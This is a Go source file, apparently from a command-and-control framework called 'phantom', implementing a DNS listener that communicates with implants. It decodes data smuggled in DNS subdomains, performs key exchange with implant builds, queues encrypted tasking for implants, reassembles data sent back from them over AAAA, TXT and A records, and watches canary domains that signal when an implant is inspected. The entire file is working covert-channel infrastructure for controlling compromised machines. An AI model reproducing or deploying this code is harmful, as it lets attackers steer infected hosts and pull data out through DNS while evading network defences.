package c2


import (
	"bytes"
	secureRand "crypto/rand"
	"encoding/binary"
	"errors"
	"fmt"
	"hash/crc32"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	consts "github.com/cryptdefender3232/phantom/client/constants"
	"github.com/cryptdefender3232/phantom/protobuf/dnspb"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"github.com/cryptdefender3232/phantom/server/core"
	"github.com/cryptdefender3232/phantom/server/cryptography"
	"github.com/cryptdefender3232/phantom/server/db"
	"github.com/cryptdefender3232/phantom/server/generate"
	phantomHandlers "github.com/cryptdefender3232/phantom/server/handlers"
	"github.com/cryptdefender3232/phantom/server/log"
	"github.com/cryptdefender3232/phantom/util/encoders"
	"github.com/miekg/dns"
	"google.golang.org/protobuf/proto"
)

const (
	sessionIDBitMask = 0x00ffffff
	messageIDBitMask = 0xff000000

	defaultMaxTXTLength = 254

	defaultMaxPendingDNSInits = 1024

	defaultPendingDNSInitTTL        = 2 * time.Minute
	defaultPendingDNSInitGCInterval = 30 * time.Second

	defaultMaxDNSInitSize = 16 * 1024
)

var (
	dnsLog                = log.NamedLogger("c2", "dns")
	implantBase64         = encoders.Base64{}
	ErrInvalidMsg         = errors.New("invalid dns message")
	ErrNoOutgoingMessages = errors.New("no outgoing messages")
	ErrMsgTooLong         = errors.New("too much data to encode")
	ErrMsgTooShort        = errors.New("too little data to encode")
)

func StartDNSListener(bindIface string, lport uint16, domains []string, canaries bool) *PhantomDNSServer {
	server := &PhantomDNSServer{
		server:       &dns.Server{Addr: fmt.Sprintf("%s:%d", bindIface, lport), Net: "udp"},
		sessions:     &sync.Map{},
		messages:     &sync.Map{},
		TTL:          0,
		MaxTXTLength: defaultMaxTXTLength,
	}
	server.startInitGC()
	dnsLog.Infof("Starting DNS listener for %v (canaries: %v) ...", domains, canaries)
	dns.HandleFunc(".", func(writer dns.ResponseWriter, req *dns.Msg) {
		defer recoverAndLogPanic(dnsLog.Errorf, "dns request callback")

		started := time.Now()
		server.HandleDNSRequest(domains, canaries, writer, req)
		dnsLog.Debugf("DNS server took %s", time.Since(started))
	})
	return server
}

type DNSSession struct {
	ID          uint32
	ImplantConn *core.ImplantConnection
	CipherCtx   *cryptography.CipherContext

	Created  time.Time
	lastSeen atomic.Int64

	dnsIdMsgIdMap   map[uint32]uint32
	outgoingMsgIDs  []uint32
	outgoingBuffers map[uint32][]byte
	outgoingMutex   *sync.RWMutex

	incomingEnvelopes map[uint32]*PendingEnvelope
	incomingMutex     *sync.Mutex
	msgCount          uint32
}

func (s *DNSSession) touch(now time.Time) {
	s.lastSeen.Store(now.UnixNano())
}

func (s *DNSSession) msgID(id uint32) uint32 {
	return uint32(id<<24) | uint32(s.ID)
}

func (s *DNSSession) nextMsgID() uint32 {
	s.msgCount++
	return s.msgID(s.msgCount % 255)
}

func (s *DNSSession) StageOutgoingEnvelope(envelope *phantompb.Envelope) error {
	dnsLog.Debugf("Staging outgoing envelope %v", envelope)
	plaintext, err := proto.Marshal(envelope)
	if err != nil {
		dnsLog.Errorf("[dns] failed to marshal outgoing message %s", err)
		return err
	}
	ciphertext, err := s.CipherCtx.Encrypt(plaintext)
	if err != nil {
		dnsLog.Errorf("[dns] failed to encrypt outgoing message %s", err)
		return err
	}

	s.outgoingMutex.Lock()
	defer s.outgoingMutex.Unlock()
	msgID := s.nextMsgID()
	s.outgoingMsgIDs = append(s.outgoingMsgIDs, msgID)
	s.outgoingBuffers[msgID] = ciphertext
	dnsLog.Debugf("Staged outgoing envelope successfully (%d bytes)", len(ciphertext))
	return nil
}

func (s *DNSSession) PopOutgoingMsgID(msg *dnspb.DNSMessage) (uint32, uint32, error) {
	s.outgoingMutex.Lock()
	defer s.outgoingMutex.Unlock()
	if len(s.outgoingMsgIDs) == 0 {
		return 0, 0, ErrNoOutgoingMessages
	}
	msgID := s.outgoingMsgIDs[0]
	s.outgoingMsgIDs = s.outgoingMsgIDs[1:]
	ciphertext, ok := s.outgoingBuffers[msgID]
	if !ok {
		return 0, 0, errors.New("no buffer for msg id")
	}
	s.dnsIdMsgIdMap[msg.ID] = msgID
	return msgID, uint32(len(ciphertext)), nil
}

func (s *DNSSession) OutgoingRead(msgID uint32, start uint32, stop uint32) ([]byte, error) {
	s.outgoingMutex.RLock()
	defer s.outgoingMutex.RUnlock()

	outgoingBuf, ok := s.outgoingBuffers[msgID]
	if !ok {
		return nil, ErrInvalidMsg
	}
	if uint32(len(outgoingBuf)) < start || uint32(len(outgoingBuf)) < stop || stop <= start {
		return nil, errors.New("invalid read boundaries")
	}
	readBuf := make([]byte, stop-start)
	copy(readBuf, outgoingBuf[start:stop])
	return readBuf, nil
}

func (s *DNSSession) ClearOutgoingEnvelope(msgID uint32) {
	s.outgoingMutex.Lock()
	defer s.outgoingMutex.Unlock()
	delete(s.outgoingBuffers, msgID)
}

func (s *DNSSession) IncomingPendingEnvelope(msgID uint32, size uint32) *PendingEnvelope {
	s.incomingMutex.Lock()
	defer s.incomingMutex.Unlock()
	if pendingMsg, ok := s.incomingEnvelopes[msgID]; ok {
		return pendingMsg
	}
	pendingMsg := &PendingEnvelope{
		Size:     size,
		received: uint32(0),
		messages: map[uint32][]byte{},
		mutex:    &sync.Mutex{},
		complete: false,
	}
	s.incomingEnvelopes[msgID] = pendingMsg
	return pendingMsg
}

func (s *DNSSession) ForwardCompletedEnvelope(msgID uint32, pending *PendingEnvelope) {
	defer recoverAndLogPanic(dnsLog.Errorf, "dns ForwardCompletedEnvelope")

	dnsLog.Debugf("[dns] dns session id: %d, msg id: %d completed message", s.ID, msgID)
	s.incomingMutex.Lock()
	delete(s.incomingEnvelopes, msgID)
	s.incomingMutex.Unlock()
	data, err := pending.Reassemble()
	if err != nil {
		dnsLog.Errorf("Failed to reassemble message %d: %s", msgID, err)
		return
	}
	plaintext, err := s.CipherCtx.Decrypt(data)
	if err != nil {
		dnsLog.Errorf("Failed to decrypt message %d: %s", msgID, err)
		return
	}
	envelope := &phantompb.Envelope{}
	err = proto.Unmarshal(plaintext, envelope)
	if err != nil {
		dnsLog.Errorf("Failed to unmarshal message %d: %s", msgID, err)
		return
	}

	s.ImplantConn.UpdateLastMessage()
	handlers := phantomHandlers.GetHandlers()
	if envelope.ID != 0 {
		s.ImplantConn.RespMutex.RLock()
		defer s.ImplantConn.RespMutex.RUnlock()
		if resp, ok := s.ImplantConn.Resp[envelope.ID]; ok {
			resp <- envelope
		}
	} else if handler, ok := handlers[envelope.Type]; ok {
		respEnvelope := handler(s.ImplantConn, envelope.Data)
		if respEnvelope != nil {
			s.ImplantConn.Send <- respEnvelope
		}
	}
}

type PendingEnvelope struct {
	Size     uint32
	received uint32
	messages map[uint32][]byte
	mutex    *sync.Mutex
	complete bool
}

type pendingInit struct {
	Created  time.Time
	Envelope *PendingEnvelope
}

func (p *PendingEnvelope) Reassemble() ([]byte, error) {
	p.mutex.Lock()
	defer p.mutex.Unlock()
	if !p.complete {
		return nil, fmt.Errorf("pending message not complete %d of %d", p.received, p.Size)
	}
	buffer := []byte{}
	keys := []uint32{}
	for k := range p.messages {
		keys = append(keys, k)
	}
	if 1 < len(keys) {
		sort.Slice(keys, func(i, j int) bool { return keys[i] < keys[j] })
	}
	for _, k := range keys {
		buffer = append(buffer, p.messages[k]...)
	}
	if len(buffer) != int(p.Size) {
		return nil, fmt.Errorf("invalid data size %d expected %d", len(buffer), p.Size)
	}
	return buffer, nil
}

func (p *PendingEnvelope) Insert(dnsMsg *dnspb.DNSMessage) bool {
	p.mutex.Lock()
	defer p.mutex.Unlock()
	if p.complete {
		return false
	}
	p.messages[dnsMsg.Start] = bytes.NewBuffer(dnsMsg.Data).Bytes()

	total := uint32(0)
	for k := range p.messages {
		total += uint32(len(p.messages[k]))
	}
	p.received = total
	p.complete = p.received >= p.Size
	return p.complete
}


type PhantomDNSServer struct {
	server       *dns.Server
	sessions     *sync.Map
	messages     *sync.Map
	TTL          uint32
	MaxTXTLength int

	pendingInits atomic.Int64
	gcStopOnce   sync.Once
	gcStop       chan struct{}
	gcDone       chan struct{}
}

func (s *PhantomDNSServer) Shutdown() error {
	s.gcStopOnce.Do(func() {
		if s.gcStop != nil {
			close(s.gcStop)
			if s.gcDone != nil {
				<-s.gcDone
			}
		}
	})
	return s.server.Shutdown()
}

func (s *PhantomDNSServer) ListenAndServe() error {
	return s.server.ListenAndServe()
}

func (s *PhantomDNSServer) startInitGC() {
	if s.gcStop != nil {
		return
	}
	s.gcStop = make(chan struct{})
	s.gcDone = make(chan struct{})
	go func() {
		defer recoverAndLogPanic(dnsLog.Errorf, "dns init gc")

		ticker := time.NewTicker(defaultPendingDNSInitGCInterval)
		defer ticker.Stop()
		defer close(s.gcDone)

		for {
			select {
			case <-ticker.C:
				s.gcPendingInits()
			case <-s.gcStop:
				return
			}
		}
	}()
}

func (s *PhantomDNSServer) gcPendingInits() {
	now := time.Now()
	var deleted int64
	s.messages.Range(func(key, value any) bool {
		p, ok := value.(*pendingInit)
		if !ok || p == nil {
			if _, loaded := s.messages.LoadAndDelete(key); loaded {
				deleted++
			}
			return true
		}
		created := p.Created
		if created.IsZero() {
			created = now
		}
		if now.Sub(created) > defaultPendingDNSInitTTL {
			if _, loaded := s.messages.LoadAndDelete(key); loaded {
				deleted++
			}
		}
		return true
	})
	if deleted > 0 {
		s.pendingInits.Add(-deleted)
	}
}

func (s *PhantomDNSServer) HandleDNSRequest(domains []string, canaries bool, writer dns.ResponseWriter, req *dns.Msg) {
	defer recoverAndLogPanic(dnsLog.Errorf, "dns HandleDNSRequest")

	if req == nil {
		dnsLog.Info("req can not be nil")
		return
	}

	if len(req.Question) < 1 {
		dnsLog.Info("No questions in DNS request")
		return
	}

	var resp *dns.Msg
	isC2, domain := s.isC2SubDomain(domains, req.Question[0].Name)
	if isC2 {
		dnsLog.Debugf("'%s' is subdomain of c2 parent '%s'", req.Question[0].Name, domain)
		resp = s.handleC2(domain, req)
	} else if canaries {
		dnsLog.Debugf("checking '%s' for DNS canary matches", req.Question[0].Name)
		resp = s.handleCanary(req)
	}
	if resp != nil {
		resp.Compress = true
		writer.WriteMsg(resp)
	} else {
		dnsLog.Infof("Invalid query, no DNS response")
	}
}

func (s *PhantomDNSServer) isC2SubDomain(domains []string, reqDomain string) (bool, string) {
	for _, parentDomain := range domains {
		if dns.IsSubDomain(parentDomain, reqDomain) {
			dnsLog.Infof("'%s' is subdomain of '%s'", reqDomain, parentDomain)
			return true, parentDomain
		}
	}
	dnsLog.Infof("'%s' is NOT subdomain of any c2 domain %v", reqDomain, domains)
	return false, ""
}

func (s *PhantomDNSServer) handleC2(domain string, req *dns.Msg) *dns.Msg {
	subdomain := req.Question[0].Name[:len(req.Question[0].Name)-len(domain)]
	dnsLog.Debugf("[dns] processing req for subdomain = %s", subdomain)
	msg, checksum, err := s.decodeSubdata(subdomain)
	if err != nil {
		dnsLog.Errorf("[dns] error decoding subdata: %v", err)
		return s.nameErrorResp(req)
	}

	if msg.Type == dnspb.DNSMessageType_INIT {
		return s.handleDNSSessionInit(domain, msg, checksum, req)
	}

	sessionValue, ok := s.sessions.Load(msg.ID & sessionIDBitMask)
	if !ok {
		dnsLog.Warnf("[dns] session not found for id %v (%v)", msg.ID, msg.ID&sessionIDBitMask)
		return s.nameErrorResp(req)
	}
	if session, ok := sessionValue.(*DNSSession); ok && session != nil {
		session.touch(time.Now())
	}

	switch msg.Type {
	case dnspb.DNSMessageType_NOP:
		return s.handleNOP(domain, msg, checksum, req)
	case dnspb.DNSMessageType_POLL:
		return s.handlePoll(domain, msg, checksum, req)
	case dnspb.DNSMessageType_DATA_FROM_IMPLANT:
		return s.handleDataFromImplant(domain, msg, checksum, req)
	case dnspb.DNSMessageType_DATA_TO_IMPLANT:
		return s.handleDataToImplant(domain, msg, checksum, req)
	case dnspb.DNSMessageType_CLEAR:
		return s.handleClear(domain, msg, checksum, req)
	}
	return nil
}

func (s *PhantomDNSServer) decodeSubdata(subdomain string) (*dnspb.DNSMessage, uint32, error) {
	subdata := strings.ToLower(strings.Join(strings.Split(subdomain, "."), ""))
	dnsLog.Debugf("subdata = %s", subdata)
	data, err := encoders.Base32{}.Decode([]byte(subdata))
	if err != nil {
		return nil, 0, ErrInvalidMsg
	}
	msg := &dnspb.DNSMessage{}
	if err := proto.Unmarshal(data, msg); err != nil {
		return nil, 0, ErrInvalidMsg
	}
	return msg, crc32.ChecksumIEEE(data), nil
}

func (s *PhantomDNSServer) nameErrorResp(req *dns.Msg) *dns.Msg {
	resp := new(dns.Msg)
	resp.SetRcode(req, dns.RcodeNameError)
	resp.Authoritative = true
	return resp
}

func (s *PhantomDNSServer) emptySuccessResp(req *dns.Msg) *dns.Msg {
	resp := new(dns.Msg)
	resp.SetReply(req)
	resp.Authoritative = true
	return resp
}

func (s *PhantomDNSServer) refusedErrorResp(req *dns.Msg) *dns.Msg {
	resp := new(dns.Msg)
	resp.SetRcode(req, dns.RcodeRefused)
	resp.Authoritative = true
	return resp
}

func (s *PhantomDNSServer) accumulateInitData(msg *dnspb.DNSMessage) ([]byte, bool, error) {
	if msg.Size == 0 {
		return nil, false, ErrInvalidMsg
	}
	if msg.Size > defaultMaxDNSInitSize {
		return nil, false, ErrInvalidMsg
	}
	pendingValue, loaded := s.messages.Load(msg.ID)
	if !loaded {
		next := s.pendingInits.Add(1)
		if int64(defaultMaxPendingDNSInits) > 0 && next > int64(defaultMaxPendingDNSInits) {
			s.pendingInits.Add(-1)
			return nil, false, ErrInvalidMsg
		}

		pendingValue = &pendingInit{
			Created: time.Now(),
			Envelope: &PendingEnvelope{
				Size:     msg.Size,
				received: uint32(0),
				messages: map[uint32][]byte{},
				mutex:    &sync.Mutex{},
				complete: false,
			},
		}
		actual, loaded := s.messages.LoadOrStore(msg.ID, pendingValue)
		if loaded {
			s.pendingInits.Add(-1)
			pendingValue = actual
		}
	}
	p, ok := pendingValue.(*pendingInit)
	if !ok || p == nil || p.Envelope == nil {
		s.deletePendingInit(msg.ID)
		return nil, false, ErrInvalidMsg
	}
	pending := p.Envelope
	if pending.Size != msg.Size && msg.Size != 0 {
		s.deletePendingInit(msg.ID)
		return nil, false, ErrInvalidMsg
	}
	if !pending.Insert(msg) {
		return nil, false, nil
	}

	if pending.received > pending.Size {
		s.deletePendingInit(msg.ID)
		return nil, false, ErrInvalidMsg
	}

	data, err := pending.Reassemble()
	s.deletePendingInit(msg.ID)
	if err != nil {
		return nil, false, err
	}
	return data, true, nil
}

func (s *PhantomDNSServer) deletePendingInit(id uint32) {
	if _, loaded := s.messages.LoadAndDelete(id); loaded {
		s.pendingInits.Add(-1)
	}
}

func (s *PhantomDNSServer) handleDNSSessionInit(domain string, msg *dnspb.DNSMessage, checksum uint32, req *dns.Msg) *dns.Msg {
	sessionID := msg.ID & sessionIDBitMask
	dnsLog.Debugf("[session init] with dns session id %d", sessionID)
	if sessionID == 0 {
		dnsLog.Warnf("[session init] invalid dns session id")
		return s.refusedErrorResp(req)
	}
	if msg.Size <= 32 {
		dnsLog.Warnf("[session init] invalid msg data length")
		return s.refusedErrorResp(req)
	}
	if existing, ok := s.sessions.Load(sessionID); ok {
		if dnsSession, ok := existing.(*DNSSession); ok && dnsSession != nil && dnsSession.CipherCtx != nil {
			dnsLog.Warnf("[session init] session is already initialized")
			return s.refusedErrorResp(req)
		}
		dnsLog.Warnf("[session init] session already exists")
		return s.refusedErrorResp(req)
	}

	initData, complete, err := s.accumulateInitData(msg)
	if err != nil {
		dnsLog.Errorf("[session init] error reassembling init data: %s", err)
		return s.refusedErrorResp(req)
	}
	if !complete {
		return s.emptySuccessResp(req)
	}
	msg.Data = initData

	var publicKeyDigest [32]byte
	copy(publicKeyDigest[:], msg.Data[:32])
	implantBuild, err := db.ImplantBuildByPublicKeyDigest(publicKeyDigest)
	if err != nil || implantBuild == nil {
		dnsLog.Errorf("[session init] error implant public key not found")
		return s.refusedErrorResp(req)
	}

	serverKeyPair := cryptography.AgeServerKeyPair()
	sessionInit, err := cryptography.AgeKeyExFromImplant(serverKeyPair.Private, implantBuild.PeerPrivateKey, msg.Data[32:])
	if err != nil {
		dnsLog.Errorf("[session init] error decrypting session init data: %s", err)
		return s.refusedErrorResp(req)
	}
	sessionKey, err := cryptography.KeyFromBytes(sessionInit)
	if err != nil {
		dnsLog.Errorf("[session init] invalid session key: %s", err)
		return s.refusedErrorResp(req)
	}

	now := time.Now()
	dnsSession := &DNSSession{
		ID:                sessionID,
		Created:           now,
		dnsIdMsgIdMap:     map[uint32]uint32{},
		outgoingMsgIDs:    []uint32{},
		outgoingBuffers:   map[uint32][]byte{},
		outgoingMutex:     &sync.RWMutex{},
		incomingEnvelopes: map[uint32]*PendingEnvelope{},
		incomingMutex:     &sync.Mutex{},
		msgCount:          uint32(0),
	}
	dnsSession.touch(now)
	dnsSession.ImplantConn = core.NewImplantConnection("dns", "n/a")
	dnsSession.CipherCtx = cryptography.NewCipherContext(sessionKey)

	if _, loaded := s.sessions.LoadOrStore(sessionID, dnsSession); loaded {
		dnsLog.Warnf("[session init] session id collision for %d", sessionID)
		return s.refusedErrorResp(req)
	}

	go func() {
		defer recoverAndLogPanic(dnsLog.Errorf, "dns session send loop")

		dnsLog.Debugf("[dns] starting implant conn send loop")
		for envelope := range dnsSession.ImplantConn.Send {
			dnsSession.StageOutgoingEnvelope(envelope)
		}
		dnsLog.Debugf("[dns] closing implant conn send loop")
	}()
	buf := make([]byte, 4)
	binary.LittleEndian.PutUint32(buf, dnsSession.ID)
	respData, err := dnsSession.CipherCtx.Encrypt(buf)
	if err != nil {
		dnsLog.Errorf("[session init] failed to encrypt msg with session key: %s", err)
		return s.refusedErrorResp(req)
	}

	resp := new(dns.Msg)
	resp.SetReply(req)
	resp.Authoritative = true
	for _, q := range req.Question {
		switch q.Qtype {

		case dns.TypeAAAA:

			chunks := splitToChunks(respData, 16)
			msg_len := len(respData)
			dnsLog.Infof("[dns] msg length: %d)", msg_len)
			for i, chunk := range chunks {
				ttl := uint32(msg_len)
				chunkIdx := uint32(i) << 8
				ttl = ttl ^ chunkIdx
				a_record := &dns.AAAA{
					Hdr:  dns.RR_Header{Name: q.Name, Rrtype: dns.TypeAAAA, Class: dns.ClassINET, Ttl: ttl},
					AAAA: chunk,
				}
				resp.Answer = append(resp.Answer, a_record)
			}

		case dns.TypeTXT:
			rawTxt, _ := implantBase64.Encode(respData)
			respTxt := string(rawTxt)
			txts := []string{}
			for start, stop := 0, 0; stop < len(respTxt); start = stop {
				stop += s.MaxTXTLength
				if len(respTxt) < stop {
					stop = len(respTxt)
				}
				txts = append(txts, respTxt[start:stop])
			}
			txt := &dns.TXT{
				Hdr: dns.RR_Header{Name: q.Name, Rrtype: dns.TypeTXT, Class: dns.ClassINET, Ttl: s.TTL},
				Txt: txts,
			}
			resp.Answer = append(resp.Answer, txt)
		}
	}
	return resp
}

func (s *PhantomDNSServer) handlePoll(domain string, msg *dnspb.DNSMessage, checksum uint32, req *dns.Msg) *dns.Msg {
	dnsLog.Debugf("[poll] with dns session id %d", msg.ID&sessionIDBitMask)
	loadSession, _ := s.sessions.Load(msg.ID & sessionIDBitMask)
	dnsSession := loadSession.(*DNSSession)
	dnsSession.touch(time.Now())

	msgID, msgLen, err := dnsSession.PopOutgoingMsgID(msg)
	if err != nil {
		if err != ErrNoOutgoingMessages {
			dnsLog.Errorf("[poll] error popping outgoing msg id: %s", err)
			return s.refusedErrorResp(req)
		} else {
			msgLen = 0
			msgID = 0
			dnsLog.Debugf("[poll] error: %s", err)
			oldID, ok := dnsSession.dnsIdMsgIdMap[msg.ID]
			if !ok {
				dnsLog.Debugf("[poll] no msg id for given request")
			} else {
				ciphertext, ok := dnsSession.outgoingBuffers[oldID]
				if !ok {
					dnsLog.Debugf("[poll] no msg for given id")
				} else {
					msgLen = uint32(len(ciphertext))
					msgID = oldID
				}
			}

		}
	}

	respData := []byte{}
	dnsLog.Debugf("[poll] manifest %d (%d bytes)", msgID, msgLen)
	respData, _ = proto.Marshal(&dnspb.DNSMessage{
		Type: dnspb.DNSMessageType_MANIFEST,
		ID:   msgID,
		Size: msgLen,
	})

	resp := new(dns.Msg)
	resp.SetReply(req)
	resp.Authoritative = true
	for _, q := range req.Question {
		switch q.Qtype {
		case dns.TypeAAAA:

			chunks := splitToChunks(respData, 16)
			msg_len := len(respData)
			dnsLog.Infof("[dns] msg length: %d)", msg_len)
			for i, chunk := range chunks {
				ttl := uint32(msg_len)
				chunkIdx := uint32(i) << 8
				ttl = ttl ^ chunkIdx
				a_record := &dns.AAAA{
					Hdr:  dns.RR_Header{Name: q.Name, Rrtype: dns.TypeAAAA, Class: dns.ClassINET, Ttl: ttl},
					AAAA: chunk,
				}
				resp.Answer = append(resp.Answer, a_record)
			}

		case dns.TypeTXT:
			rawTxt, _ := implantBase64.Encode(respData)
			respTxt := string(rawTxt)
			txts := []string{}
			for start, stop := 0, 0; stop < len(respTxt); start = stop {
				stop += s.MaxTXTLength
				if len(respTxt) < stop {
					stop = len(respTxt)
				}
				txts = append(txts, respTxt[start:stop])
			}
			txt := &dns.TXT{
				Hdr: dns.RR_Header{Name: q.Name, Rrtype: dns.TypeTXT, Class: dns.ClassINET, Ttl: s.TTL},
				Txt: txts,
			}
			resp.Answer = append(resp.Answer, txt)
		}
	}

	return resp
}

func (s *PhantomDNSServer) handleDataFromImplant(domain string, msg *dnspb.DNSMessage, checksum uint32, req *dns.Msg) *dns.Msg {
	dnsLog.Debugf("[from implant] dns session id %d", msg.ID&sessionIDBitMask)
	loadSession, _ := s.sessions.Load(msg.ID & sessionIDBitMask)
	dnsSession := loadSession.(*DNSSession)
	dnsSession.touch(time.Now())
	dnsLog.Debugf("[from implant] msg id: %d, size: %d", msg.ID, msg.Size)
	pending := dnsSession.IncomingPendingEnvelope(msg.ID, msg.Size)
	complete := pending.Insert(msg)
	if complete {
		go func() {
			defer recoverAndLogPanic(dnsLog.Errorf, "dns completed envelope dispatch")
			dnsSession.ForwardCompletedEnvelope(msg.ID, pending)
		}()
	}

	resp := new(dns.Msg)
	resp.SetReply(req)
	for _, q := range req.Question {
		switch q.Qtype {
		case dns.TypeA:
			resp.Authoritative = true
			respBuf := make([]byte, 4)
			binary.LittleEndian.PutUint32(respBuf, checksum)
			a := &dns.A{
				Hdr: dns.RR_Header{Name: q.Name, Rrtype: dns.TypeA, Class: dns.ClassINET, Ttl: s.TTL},
				A:   respBuf,
			}
			resp.Answer = append(resp.Answer, a)
		}
	}
	return resp
}

func (s *PhantomDNSServer) handleDataToImplant(domain string, msg *dnspb.DNSMessage, checksum uint32, req *dns.Msg) *dns.Msg {
	dnsLog.Debugf("[to implant] dns session id %d", msg.ID&sessionIDBitMask)
	loadSession, _ := s.sessions.Load(msg.ID & sessionIDBitMask)
	dnsSession := loadSession.(*DNSSession)
	dnsSession.touch(time.Now())

	data, err := dnsSession.OutgoingRead(msg.ID, msg.Start, msg.Stop)
	if err != nil {
		dnsLog.Errorf("[to implant] read failed: %s", err)
		return s.refusedErrorResp(req)
	}

	respData, _ := proto.Marshal(&dnspb.DNSMessage{
		Start: msg.Start,
		Data:  data,
	})

	resp := new(dns.Msg)
	resp.SetReply(req)
	resp.Authoritative = true
	for _, q := range req.Question {
		switch q.Qtype {
		case dns.TypeAAAA:

			chunks := splitToChunks(respData, 16)
			msg_len := len(respData)
			dnsLog.Infof("[dns] msg length: %d)", msg_len)
			for i, chunk := range chunks {
				ttl := uint32(msg_len)
				chunkIdx := uint32(i) << 8
				ttl = ttl ^ chunkIdx
				a_record := &dns.AAAA{
					Hdr:  dns.RR_Header{Name: q.Name, Rrtype: dns.TypeAAAA, Class: dns.ClassINET, Ttl: ttl},
					AAAA: chunk,
				}
				resp.Answer = append(resp.Answer, a_record)
			}

		case dns.TypeTXT:
			rawTxt, _ := implantBase64.Encode(respData)
			respTxt := string(rawTxt)
			txts := []string{}
			for start, stop := 0, 0; stop < len(respTxt); start = stop {
				stop += s.MaxTXTLength
				if len(respTxt) < stop {
					stop = len(respTxt)
				}
				txts = append(txts, respTxt[start:stop])
			}
			txt := &dns.TXT{
				Hdr: dns.RR_Header{Name: q.Name, Rrtype: dns.TypeTXT, Class: dns.ClassINET, Ttl: s.TTL},
				Txt: txts,
			}
			resp.Answer = append(resp.Answer, txt)
		}
	}
	return resp
}

func (s *PhantomDNSServer) handleClear(domain string, msg *dnspb.DNSMessage, checksum uint32, req *dns.Msg) *dns.Msg {
	dnsLog.Debugf("[clear] dns session id %d", msg.ID&sessionIDBitMask)
	loadSession, _ := s.sessions.Load(msg.ID & sessionIDBitMask)
	dnsSession := loadSession.(*DNSSession)
	dnsSession.touch(time.Now())
	dnsSession.ClearOutgoingEnvelope(msg.ID)

	respBuf := make([]byte, 4)
	binary.LittleEndian.PutUint32(respBuf, checksum)

	resp := new(dns.Msg)
	resp.SetReply(req)
	resp.Authoritative = true
	for _, q := range req.Question {
		switch q.Qtype {
		case dns.TypeA:
			a := &dns.A{
				Hdr: dns.RR_Header{Name: q.Name, Rrtype: dns.TypeA, Class: dns.ClassINET, Ttl: s.TTL},
				A:   respBuf,
			}
			resp.Answer = append(resp.Answer, a)
		case dns.TypeTXT:
			rawTxt, _ := implantBase64.Encode(respBuf)
			respTxt := string(rawTxt)
			txts := []string{}
			for start, stop := 0, 0; stop < len(respTxt); start = stop {
				stop += s.MaxTXTLength
				if len(respTxt) < stop {
					stop = len(respTxt)
				}
				txts = append(txts, respTxt[start:stop])
			}
			txt := &dns.TXT{
				Hdr: dns.RR_Header{Name: q.Name, Rrtype: dns.TypeTXT, Class: dns.ClassINET, Ttl: s.TTL},
				Txt: txts,
			}
			resp.Answer = append(resp.Answer, txt)
		}
	}
	return resp
}

func (s *PhantomDNSServer) handleNOP(domain string, msg *dnspb.DNSMessage, checksum uint32, req *dns.Msg) *dns.Msg {
	dnsLog.Debugf("[nop] request checksum: %d", checksum)
	resp := new(dns.Msg)
	resp.SetReply(req)
	resp.Authoritative = true
	respBuf := make([]byte, 4)
	binary.LittleEndian.PutUint32(respBuf, checksum)
	for _, q := range req.Question {
		switch q.Qtype {
		case dns.TypeA:
			a := &dns.A{
				Hdr: dns.RR_Header{Name: q.Name, Rrtype: dns.TypeA, Class: dns.ClassINET, Ttl: s.TTL},
				A:   respBuf,
			}
			resp.Answer = append(resp.Answer, a)
		}
	}
	return resp
}

func (s *PhantomDNSServer) handleCanary(req *dns.Msg) *dns.Msg {
	go func() {
		defer recoverAndLogPanic(dnsLog.Errorf, "dns handleCanary")

		reqDomain := strings.ToLower(req.Question[0].Name)
		if !strings.HasSuffix(reqDomain, ".") {
			reqDomain += "."
		}
		canary, err := db.CanaryByDomain(reqDomain)
		if err != nil {
			dnsLog.Errorf("Failed to find canary: %s", err)
			return
		}
		if canary != nil {
			dnsLog.Warnf("DNS canary tripped for '%s'", canary.ImplantName)
			if !canary.Triggered {
				defer core.EventBroker.Publish(core.Event{
					Session: &core.Session{
						Name: canary.ImplantName,
					},
					Data:      []byte(canary.Domain),
					EventType: consts.CanaryEvent,
				})
				canary.Triggered = true
				canary.FirstTriggered = time.Now().Format(time.RFC1123)
			}
			canary.LatestTrigger = time.Now().Format(time.RFC1123)
			canary.Count++
			generate.UpdateCanary(canary)
		}
	}()
	return s.nameErrorResp(req)
}

func dnsSessionID() uint32 {
	randBuf := make([]byte, 4)
	for {
		secureRand.Read(randBuf)
		if randBuf[0] == 0 {
			continue
		}
		if randBuf[len(randBuf)-1] == 0 {
			continue
		}
		break
	}
	dnsSessionID := binary.LittleEndian.Uint32(randBuf)
	return dnsSessionID
}

func splitToChunks(data []byte, chunkSize int) [][]byte {
	var chunks [][]byte

	for i := 0; i < len(data); i += chunkSize {
		end := i + chunkSize

		if end > len(data) {
			end = len(data)
		}

		chunk := make([]byte, chunkSize)
		copy(chunk, data[i:end])

		chunks = append(chunks, chunk)
	}

	return chunks
}
